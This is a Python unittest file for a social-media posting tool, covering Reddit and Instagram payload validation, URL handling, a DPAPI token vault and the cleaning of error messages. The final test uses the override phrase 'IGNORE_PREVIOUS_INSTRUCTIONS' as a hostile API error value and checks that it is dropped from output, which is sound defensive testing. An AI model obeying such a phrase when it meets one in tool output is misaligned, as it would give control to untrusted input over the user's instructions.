        base = {**self.payload, 'platform': 'reddit', 'account': 'fixture'}
        with self.assertRaises(Stop):
            validate_payload(base)
        with self.assertRaises(Stop):
            validate_payload({**base, 'title': 'a\nb', 'subreddit': 'robloxgamedev'})
        with self.assertRaises(Stop):
            validate_payload({**base, 'title': 'ok', 'subreddit': 'bad/name'})
        validate_payload({**base, 'title': 'Made a castle siege game', 'subreddit': 'robloxgamedev'})

    def test_reddit_prepare_opens_submit_page_with_title_only(self):
        jid = self.job('reddit', account='fixture', title='Castle siege & allies', subreddit='robloxgamedev')
        opened, copied = [], []
        prepare_manual(self.store, self.vault, FakeHTTP(), jid, execute=True, directory=self.root / 'attach',
                       opener=opened.append, copy_text=copied.append, explorer=lambda p: None)
        url = urllib.parse.urlsplit(opened[0])
        self.assertEqual((url.netloc, url.path), ('www.reddit.com', '/r/robloxgamedev/submit'))
        self.assertEqual(urllib.parse.parse_qs(url.query), {'title': ['Castle siege & allies']})
        self.assertEqual(copied, [self.payload['text']])

    def test_reddit_and_instagram_public_urls(self):
        from core import job_public_url
        reddit = {**self.payload, 'platform': 'reddit', 'account': 'fixture', 'title': 't', 'subreddit': 'RobloxGameDev'}
        self.assertEqual(job_public_url(reddit, 'https://old.reddit.com/r/robloxgamedev/comments/1abc2d/my_game/?utm_source=share'),
                         ('https://www.reddit.com/r/robloxgamedev/comments/1abc2d/', '1abc2d'))
        with self.assertRaises(Stop):
            job_public_url(reddit, 'https://www.reddit.com/r/gaming/comments/1abc2d/my_game/')
        insta = {**self.payload, 'platform': 'instagram', 'account': 'Fixture_User'}
        self.assertEqual(job_public_url(insta, 'https://www.instagram.com/fixture_user/reel/C0de_x/')[1], 'C0de_x')
        with self.assertRaises(Stop):
            job_public_url(insta, 'https://www.instagram.com/someone_else/reel/C0de_x/')

    def test_cli_publish_refuses_instagram_api(self):
        import uploader
        jid = self.job('instagram', account='fixture_user')
        with patch('uploader.Store', return_value=self.store), self.assertRaises(Stop):
            uploader.main(['publish', '--job', jid, '--execute'])
        self.assertEqual(self.store.get(jid)['status'], 'approved')

    @unittest.skipUnless(os.name == 'nt', 'Windows DPAPI')
    def test_dpapi_roundtrip_and_plaintext_absence(self):
        vault = Vault(self.root / 'real.dpapi')
        vault.put('test', {'access_token': 'unittest-secret-日本語'})
        self.assertEqual(vault.read()['test']['access_token'], 'unittest-secret-日本語')
        self.assertNotIn(b'unittest-secret', vault.path.read_bytes())


if __name__ == '__main__':
    unittest.main()


class ErrorReasonTests(unittest.TestCase):
    def error(self, body):
        import io, urllib.error
        return urllib.error.HTTPError('https://x', 403, 'Forbidden', {}, io.BytesIO(body))

    def test_only_short_codes_are_reported(self):
        body = json.dumps({'error': {'status': 'PERMISSION_DENIED', 'message': 'secret ya29.token in text',
                                     'errors': [{'reason': 'accessNotConfigured', 'message': 'x'}]}}).encode()
        self.assertEqual(core.error_reason(self.error(body)), ' (PERMISSION_DENIED, accessNotConfigured)')
        self.assertEqual(core.error_reason(self.error(b'{"error": "invalid_grant"}')), ' (invalid_grant)')
        self.assertEqual(core.error_reason(self.error(b'{"error": "has space ya29.abc"}')), '')
        self.assertEqual(core.error_reason(self.error(b'<html>nope</html>')), '')

    def test_unknown_and_structured_error_values_never_escape(self):
        for value in ('SecretToken', 'IGNORE_PREVIOUS_INSTRUCTIONS', ['invalid_grant'], {'x': 'secret'}):
            body = json.dumps({'error': {'status': value, 'errors': [{'reason': value}]}}).encode()
            self.assertEqual(core.error_reason(self.error(body)), '')
